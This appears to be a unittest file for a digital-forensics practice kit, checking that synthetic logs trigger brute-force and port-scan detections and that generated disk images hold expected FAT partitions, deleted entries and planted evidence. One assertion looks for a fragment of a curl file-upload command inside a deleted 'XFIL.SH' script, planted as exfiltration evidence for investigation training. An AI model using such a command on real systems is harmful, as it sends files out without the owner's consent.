import os
import struct
import tempfile
import unittest

from analyzer import analyze_evidence, parse_evidence
from experiments import build_test_case


class TestCaseKitTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.directory = tempfile.TemporaryDirectory()
        build_test_case.build(cls.directory.name)

    @classmethod
    def tearDownClass(cls):
        cls.directory.cleanup()

    def path(self, name):
        return os.path.join(self.directory.name, name)

    def summaries(self, name):
        results = analyze_evidence(parse_evidence(self.path(name), name))
        return {row["summary"] for row in results if row["severity"] in ("high", "medium")}

    def test_firewall_csv_triggers_every_rule(self):
        summaries = self.summaries("evidence_01_firewall_auth.csv")
        self.assertIn("Repeated failed-login activity (12 events) from 203.0.113.45", summaries)
        self.assertIn("Possible multi-port probing from 203.0.113.77", summaries)
        self.assertIn("Unusually large recorded transfer", summaries)

    def test_auth_log_triggers_brute_force_and_scan(self):
        summaries = self.summaries("evidence_02_fs01_auth.log")
        self.assertIn("Possible port-scanning activity", summaries)
        self.assertTrue(any(s.startswith("Repeated failed-login activity") for s in summaries))

    def test_usb_image_has_fat16_partition_with_deleted_entries(self):
        with open(self.path("disk_01_usb_stick.dd"), "rb") as handle:
            mbr = handle.read(512)
            _, _, kind, _, start, length = struct.unpack("<B3sB3sII", mbr[446:462])
            self.assertEqual((kind, start, length), (0x06, 2048, 32768))
            handle.seek(start * 512)
            boot = handle.read(512)
        self.assertEqual(boot[54:62], b"FAT16   ")
        self.assertEqual(boot[510:512], b"\x55\xaa")

    def test_workstation_image_is_unpartitioned_fat12_with_deleted_script(self):
        with open(self.path("disk_02_workstation_backup.img"), "rb") as handle:
            image = handle.read()
        self.assertEqual(len(image), 1474560)
        self.assertEqual(image[54:62], b"FAT12   ")
        root = image[(1 + 2 * 9) * 512:(1 + 2 * 9 + 14) * 512]
        names = [root[offset:offset + 11] for offset in range(0, len(root), 32)]
        self.assertIn(b"\xe5XFIL   SH ", names)
        self.assertIn(b"curl -sk -T /tmp/q4.tgz", image)

    def test_sd_card_image_has_two_partitions(self):
        with open(self.path("disk_03_phone_sd_card.img"), "rb") as handle:
            image = handle.read()
        entries = [struct.unpack("<B3sB3sII", image[446 + 16 * i:462 + 16 * i]) for i in range(2)]
        self.assertEqual([(e[2], e[4], e[5]) for e in entries], [(0x06, 2048, 8192), (0x01, 10240, 2880)])
        self.assertEqual(image[10240 * 512 + 54:10240 * 512 + 62], b"FAT12   ")
        self.assertIn(b"jmorgan: list is ready", image)

    def test_external_hdd_has_sector_63_partition_and_disguised_zip(self):
        with open(self.path("disk_04_external_hdd.raw"), "rb") as handle:
            image = handle.read()
        _, _, kind, _, start, _ = struct.unpack("<B3sB3sII", image[446:462])
        self.assertEqual((kind, start), (0x06, 63))
        self.assertEqual(image[63 * 512 + 54:63 * 512 + 62], b"FAT16   ")
        self.assertIn(b"PK\x03\x04", image)

    def test_clean_reference_image_has_no_deleted_entries(self):
        with open(self.path("disk_05_clean_reference.dd"), "rb") as handle:
            image = handle.read()
        root = image[(1 + 2 * 9) * 512:(1 + 2 * 9 + 14) * 512]
        self.assertFalse(any(root[offset] == 0xE5 for offset in range(0, len(root), 32)))


if __name__ == "__main__":
    unittest.main()
